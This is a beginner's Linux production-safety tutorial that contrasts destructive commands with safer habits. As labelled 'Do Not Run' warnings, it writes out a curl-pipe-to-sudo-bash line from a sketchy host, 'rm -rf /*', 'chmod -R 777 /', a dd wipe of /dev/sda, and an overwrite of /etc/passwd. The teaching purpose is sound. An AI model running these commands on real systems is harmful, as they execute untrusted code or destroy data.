---
date: "2025-11-21 16:34"
title: The Linux Production Safety Guide
description: "The commands and habits behind avoidable Linux production incidents: why each is dangerous, the safer way to do the job, and what to do after a mistake."
---

# The "Don't Do This" Guide

!!! tip "Part of Day One"
    This is the seventh and final article in the [Day One: Getting Started](overview.md) series. Read this before making any changes to a production server.

Knowing what to do on a production server is only half the job. The other half is what **not** to do.

None of the mistakes in this guide are exotic. They're everyday commands and habits, which is why they keep causing self-inflicted outages, and experience doesn't make anyone immune to them. Each section names the danger, shows what goes wrong, and gives the safer way to get the same job done.

**Read this before you do anything with `sudo`.**

---

## The Cardinal Rules

Three rules come before any specific command, because they apply to all of them.

### Rule 1: Don't Run Commands You Don't Understand

A forum answer, a chat message, or an AI assistant suggests "just run this":

``` bash title="🚨 DANGER (Destructive): Do Not Run" linenums="1"
curl -s http://sketchy-site.com/fix.sh | sudo bash
```

**Never do this.** It downloads code you haven't seen, over an unencrypted connection anyone in between could tamper with, and runs it as root. Even from a trusted site, piping straight into a shell means running whatever arrives. If a vendor's install instructions really do use a script, download it, read it, and only then run it, or install from the distribution's package manager instead.

Even when a command looks harmless, understand each part before running it:

- `rm` deletes things
- `>` overwrites files
- `chmod 777` makes everything writable by everyone
- `dd` can destroy disks

**When in doubt:** ask someone, or look it up. Don't run it to see what happens.

---

### Rule 2: Don't Make Changes Without Understanding Impact

Before changing anything, ask:

1. **What does this change do?**
2. **What could go wrong?**
3. **How do I undo it?**
4. **Is anyone else affected?**

If you can't answer these questions, you're not ready to make the change.

---

### Rule 3: Test in Lower Environments First

Teams keep separate environments so that changes can fail somewhere cheap first:

``` text title="The Environment Ladder"
Development → Staging → Production
 (yours)     (shared)    (customers)
```

A mistake in development affects you, one in staging affects your colleagues, and one in production affects customers. **Never** try a change in production for the first time when a staging environment exists.

---

## The Dangerous Commands

A handful of commands do the most damage when they're run by mistake. Each one below has a legitimate use, which is exactly why you'll be tempted to run it.

### rm - Delete With Extreme Prejudice

`rm` doesn't move files to a trash folder. It removes them, and on a server there's usually no undo short of restoring a backup.

``` bash title="🚨 DANGER (Destructive): Do Not Run" linenums="1"
rm -rf /*                   # (1)!
rm -rf /home/*              # (2)!
rm -rf ./*                  # (3)!
rm -rf $DIR/                # (4)!
```

1. Deletes every file on the system. GNU `rm` refuses a bare `rm -rf /` by default (a safeguard called `--preserve-root`), but the shell expands `/*` into every top-level directory first, and the safeguard doesn't apply to those.
2. Deletes every user's home directory.
3. Deletes everything in the current directory, so it depends entirely on where you are.
4. If the variable `$DIR` is empty or unset, this becomes `rm -rf /`. A script with this line is one missing setting away from disaster.

!!! danger "The -rf Flags"
    - `-r` = recursive: delete directories and everything inside them
    - `-f` = force: never ask for confirmation, and ignore files that don't exist

    Together, they delete everything without asking. One typo, or one empty variable, and the data is gone.

**Safer habits:**

``` bash title="⚠️ Caution (Modifies Files): Safer Deletion" linenums="1"
ls /path/to/delete      # (1)!
rm -ri /path/to/delete  # (2)!
```

1. Look at exactly what you're about to delete, using the same path you'll give `rm`.
2. `-r` still recurses into directories, but dropping `-f` and adding `-i` makes `rm` **i**nteractive: it asks before deleting each file. Slower, and it catches the mistake before it happens.

---

### chmod 777 - The Security Disaster

A blanket `777` is the usual reaction to a "Permission denied" that's been fought for too long:

``` bash title="🚨 DANGER (Insecure): Do Not Run" linenums="1"
chmod 777 /var/www/app        # (1)!
chmod -R 777 /                # (2)!
```

1. Anyone on the system can now read, change, and run everything in the directory.
2. Makes every file on the system writable by every account, including the ones that control logins and `sudo`. There's no practical way back; the server has to be rebuilt.

`777` means: owner, group, AND everyone else can read, write, and execute.

**What's wrong with this?**

- Any user on the system can modify your files
- An attacker who gets even a minimal account can now modify everything
- Some programs refuse files with loose permissions: SSH, for example, won't use a private key that other accounts can read

**What to do instead:**

``` bash title="⚠️ Caution (Modifies Permissions): Proper Permissions" linenums="1"
ls -l /path/to/file             # (1)!
chmod 640 /path/to/file         # (2)!
chmod 750 /path/to/directory    # (3)!
```

1. Check the current permissions first, and ask what they should be if you're not sure.
2. Owner can read and write, group can read, everyone else gets nothing.
3. Owner has full access, group can enter and list, everyone else gets nothing.

---

### Restarting Services in Production

Restarting a service, or the whole server, is one of the most common production changes, and one of the most disruptive:

``` bash title="🚨 DANGER (Disrupts Service): Think Before Running" linenums="1"
sudo systemctl restart nginx
sudo systemctl restart orders-api
sudo reboot
```

These commands cause **downtime**. Even a quick restart drops the connections in progress.

**Before restarting anything:**

1. Is this production?
2. What depends on this service?
3. Is there a maintenance window?
4. Have you told anyone?
5. Is there a rollback plan?

**Better approach:**

- Ask: "Is it okay to restart nginx on prod?"
- Check whether there's an on-call procedure
- Schedule a maintenance window if needed
- Use `reload` instead of `restart` where the service supports it

``` bash title="⚠️ Caution (Modifies a Running Service): Reload vs Restart" linenums="1"
sudo systemctl reload nginx  # (1)!
sudo systemctl restart nginx # (2)!
```

1. nginx re-reads its configuration and starts new worker processes, while the old ones finish the requests they're serving. No connections drop.
2. A full stop and start: every connection in progress is dropped.

Not every service supports `reload`; `systemctl show -p CanReload servicename` tells you whether this one does.

---

### kill -9 - The Last Resort

When a process won't respond, `kill -9` is often the first command people reach for. It should be the last:

``` bash title="🚨 DANGER (Destructive): Last Resort Only" linenums="1"
kill 4321      # (1)!
kill -9 4321   # (2)!
```

1. Sends `SIGTERM`, the default signal: a request to stop. The program can finish writing files, close connections and clean up before it exits.
2. Sends `SIGKILL`, which the program never sees: the kernel ends it on the spot. Anything half-written stays half-written, temporary and lock files stay behind, and the program's own shutdown steps never run.

Send a plain `kill` first and give the process time to exit. Reach for `-9` only when it's clearly stuck, and on a production server, only after telling the team. Better still, stop services with `systemctl stop`, which sends `SIGTERM` itself and escalates only after a timeout.

---

### Writing to System Files

Shell redirection is the quickest way to change a file, and the quickest way to destroy one:

``` bash title="🚨 DANGER (Destructive): Do Not Run" linenums="1"
echo "something" > /etc/hosts      # (1)!
cat something > /etc/passwd        # (2)!
> /var/log/nginx/error.log         # (3)!
```

1. Replaces the whole file with one line.
2. Replaces the list of user accounts: nobody can log in.
3. Empties the log file, along with the evidence you might need.

The `>` operator **overwrites** a file; `>>` appends to it. One missing character turns an addition into a deletion.

**Before writing to any file:**

1. Is this a system file?
2. Do you have a backup?
3. Are you using `>` or `>>`?
4. Have you tested this command?

**Safer approach:**

``` bash title="⚠️ Caution (Modifies Files): Safer File Editing" linenums="1"
sudo cp -p /etc/hosts /etc/hosts.backup   # (1)!
sudoedit /etc/hosts                       # (2)!
diff /etc/hosts.backup /etc/hosts         # (3)!
```

1. A backup first. `-p` keeps the original's permissions and timestamps.
2. Edit through `sudoedit`, covered below.
3. Check exactly what changed.

!!! warning "Where you put a backup matters"
    Many services load every file in their configuration directories. On Debian and Ubuntu, nginx loads everything in `sites-enabled/`, so a `site.conf.backup` there becomes a second, conflicting copy of the site. Keep backups out of directories a service reads from, or in your home directory.

---

### dd - The Disk Destroyer

`dd` copies raw data straight onto devices, bypassing the filesystem entirely:

``` bash title="🚨 DANGER (Destructive): Will Destroy the Disk" linenums="1"
sudo dd if=/dev/zero of=/dev/sda  # (1)!
```

1. Overwrites the first disk with zeros: the operating system, the data, everything.

If you see `dd` in a command, check the `of=` (output file) target twice. A wrong target destroys data instantly, with no confirmation.

---

## Things That Seem Safe But Aren't

Some everyday actions look harmless, and cause more incidents than the obviously dangerous commands because nobody hesitates before them.

### Editing Config Files Directly

Opening a system file in an editor with `sudo` is where many people start:

``` bash title="⚠️ Caution (Modifies Files): Risky" linenums="1"
sudo vim /etc/nginx/nginx.conf
```

This isn't dangerous by itself, but:

- One syntax error can break the service
- You might accidentally save a half-finished edit
- The editor runs as root, so anything it can do (including running shell commands) runs as root too

**The right tool: `sudoedit`**

`sudoedit` (also spelled `sudo -e`) is the correct way to edit system files. It:

1. Makes a temporary copy of the file
2. Opens the copy in **your own editor**, running as you, not as root (chosen by the `SUDO_EDITOR`, `VISUAL` or `EDITOR` environment variables, in that order)
3. Writes back to the original only if you saved a change

If you quit without saving, the original file is untouched.

``` bash title="⚠️ Caution (Modifies Files): The Safe Way to Edit System Files" linenums="1"
sudoedit /etc/nginx/nginx.conf
# or equivalently:
sudo -e /etc/nginx/nginx.conf
```

**Set your preferred editor** (add this to your `~/.bashrc`):

``` bash title="Set Your Editor" linenums="1"
export EDITOR=nano   # (1)!
```

1. Or `vim`, `micro`, and so on: whichever editor you prefer.

**After editing, test and reload:**

``` bash title="⚠️ Caution (Modifies a Running Service): Test and Reload" linenums="1"
sudo nginx -t                 # (1)!
sudo systemctl reload nginx   # (2)!
```

1. Checks the new configuration for errors without applying it.
2. Only reload if the test passes.

### Running Scripts Without Reading Them

A script from a colleague's directory or a ticket attachment runs with whatever privileges you give it:

``` bash title="🚨 DANGER (Unknown Effects): Risky" linenums="1"
sudo ./fix-everything.sh
```

**Always read the script first:**

``` bash title="✅ Safe: Check Script Contents" linenums="1"
less ./fix-everything.sh
```

Look for `rm`, `dd`, `chmod`, service restarts, downloads (`curl`, `wget`), or anything you don't understand.

### Copying Commands from the Internet

A command copied from a forum answer, a blog post, or an AI assistant might be:

- Outdated
- Written for a different Linux distribution
- Missing context
- Wrong in a way that only shows on your system
- Malicious (rare but possible)

**Always understand before running:**

- What does each part of the command do?
- Is this appropriate for your system?
- What's the worst that could happen?

The same applies with more force to AI coding tools that can run commands themselves. Don't give one a shell on a production server; anything it runs there, it runs with your access.

---

## Production Safety Checklist

The rules above, as a list to run through before any change in production:

| Check | Question |
|-------|----------|
| ✅ | Do I understand what this command does? |
| ✅ | Have I tested this in a lower environment? |
| ✅ | Do I have a rollback plan? |
| ✅ | Have I made a backup (if applicable)? |
| ✅ | Does anyone else need to know? |
| ✅ | Is there a change management process I should follow? |
| ✅ | Am I comfortable explaining this to my team lead? |

If any answer is "no", **stop and get help**.

---

## Practice Problems

The first problem walks through a real change on a test server; the second is a judgement call with no commands at all.

??? question "Problem 1: Safe Config Edit Workflow"
    On a test server, you need to change the `worker_processes` setting in `/etc/nginx/nginx.conf`. Walk through the safe sequence: read the current value, back up, edit, test, apply, and know how to undo it.

    **Hint:** six steps, and only the last two touch the running service.

    ??? tip "Answer"
        ``` bash title="⚠️ Caution (Modifies Files): Safe Config Change Workflow" linenums="1"
        grep "worker_processes" /etc/nginx/nginx.conf                # (1)!
        sudo nginx -t                                                # (2)!
        sudo cp -p /etc/nginx/nginx.conf ~/nginx.conf.backup          # (3)!
        sudoedit /etc/nginx/nginx.conf                               # (4)!
        sudo nginx -t                                                # (5)!
        sudo systemctl reload nginx                                  # (6)!
        ```

        1. Read the current value (read-only).
        2. Confirm the *current* configuration passes its test, so any later failure is yours.
        3. Back up to your home directory, outside any directory nginx reads.
        4. Make the change.
        5. Test the new configuration before applying it.
        6. Apply it without dropping connections.

        If the test in step 5 fails, nothing is running the new configuration yet: fix the edit, or restore the backup. If something breaks after step 6:

        ``` bash title="⚠️ Caution (Modifies Files): Restore from Backup" linenums="1"
        sudo cp -p ~/nginx.conf.backup /etc/nginx/nginx.conf
        sudo nginx -t
        sudo systemctl reload nginx
        ```

??? question "Problem 2: The Pre-Change Checklist"
    Your team lead asks you to restart the `orders-api` service on a production server. Before touching the keyboard, what questions do you need answers to?

    ??? tip "Answer"
        Work through the production safety checklist:

        1. **Do I understand what `systemctl restart orders-api` does?** The service stops and starts again, and every request in progress fails.
        2. **Have I tested this in staging?** Is there a staging server to try it on first?
        3. **Do I have a rollback plan?** If the service doesn't come back up, what's the procedure, and who knows it?
        4. **Does anyone else need to know?** Are customers using it right now? Does the on-call engineer know?
        5. **Is there a change management process?** Does this need a ticket, an approval, or a maintenance window?
        6. **Am I comfortable explaining this to my team lead?** If not, ask before acting.

        If any answer is "no" or "I don't know", stop and ask before going ahead.

## When Things Go Wrong

Mistakes happen to everyone who works on servers; what matters is the next ten minutes.

### Don't Panic

Panic leads to a second, worse mistake. Take your hands off the keyboard for a moment.

### Stop Making Changes

Don't try to "fix" it with more commands. Each one changes the evidence and can make it worse.

### Document What Happened

What command did you run? At what time? On which server? Your shell history (`history | tail -20`) has the exact commands.

### Ask for Help

Tell your team immediately. The longer you wait, the worse it gets.

> "Hey, I ran [command] on [server] at [time] and now [symptom]. I need help."

That message gets help faster than anything you'll try alone.

### Learn from It

Every outage is a chance to make the next one less likely. Good teams hold blameless postmortems: reviews that look for what in the system allowed the mistake, not for someone to blame.

---

## The Escape Hatches

When something is going wrong, three moves stop the damage or undo it.

### Ctrl+C - Stop Current Command

If a command is running and you want to stop it, press:

``` text title="Interrupt the Running Command"
Ctrl+C
```

It sends `SIGINT`, which asks the command to stop; most stop at once.

### Undo Recent File Edit

If you just edited a file and the service is broken:

``` bash title="⚠️ Caution (Modifies Files): Restore Backup" linenums="1"
sudo cp -p ~/nginx.conf.backup /etc/nginx/nginx.conf
sudo nginx -t
sudo systemctl reload nginx
```

### Check What Changed

`diff` compares the backup with the current file and prints only the lines that differ:

``` bash title="✅ Safe: Diff Against Backup" linenums="1"
diff ~/nginx.conf.backup /etc/nginx/nginx.conf
```

---

## Quick Reference: Safe vs Dangerous

The commands from Day One, sorted by whether they can change anything:

| Safe (Read-Only) | Dangerous (Modifies) |
|------------------|----------------------|
| `ls`, `cat`, `less` | `rm`, `mv`, `cp` |
| `grep`, `find` | `chmod`, `chown` |
| `ps`, `top` | `kill`, `pkill` (and `kill -9` above all) |
| `systemctl status` | `systemctl restart/stop` |
| `df`, `du` | `dd`, `mkfs` |
| `git log`, `git status` | `git push`, `git reset` |

---

## The Golden Rules Summary

1. **Understand before you run**: don't execute commands blindly
2. **Test in staging first**: production is not for experiments
3. **Make backups**: before changing any config file, and outside the directories services read
4. **Ask if unsure**: nobody knows everything
5. **Communicate**: tell people before and after changes
6. **Have a rollback plan**: know how to undo
7. **Stay calm**: panic makes mistakes worse

---

## You've Completed Day One!

Across the seven articles, you've covered how to:

- ✅ Connect to a server via SSH
- ✅ Orient yourself on a new system
- ✅ Understand your permissions
- ✅ Explore safely
- ✅ Read logs
- ✅ Find documentation and understand what's running
- ✅ Avoid dangerous mistakes

## What's Next

If you needed to work safely on a Linux server, Day One is complete; for anyone who will administer Linux, [Essentials](../essentials/overview.md) continues with the filesystem layout, managing permissions and user accounts, processes, pipes, `grep`, and Bash scripting.

---

## Further Reading

### Command References

- `man cp` — the `-p` flag preserves permissions and timestamps when making backups
- `man diff` — compare two files to see exactly what changed
- `man chmod` — permission notation, before you change it
- `man 7 signal` — every signal, including `SIGTERM` and `SIGKILL`, and what each one does
- `man sudo` — including `sudoedit` and how it chooses an editor

### Deep Dives

- [Google SRE Book - Embracing Risk](https://sre.google/sre-book/embracing-risk/) — how production teams decide how much risk a change can carry
- [Google SRE Book - Postmortem Culture](https://sre.google/sre-book/postmortem-culture/) — blameless incident reviews, and why they work
- [The Art of Unix Programming](http://www.catb.org/esr/writings/taoup/) — classic Unix design philosophy, including the principle of least surprise

### Related Articles

- [Understanding Your Permissions](permissions.md) — know what you're allowed to do before you do it
- [Reading Logs](reading_logs.md) — when something goes wrong, logs are how you find out what happened
- [Day One Overview](overview.md) — the complete Day One series
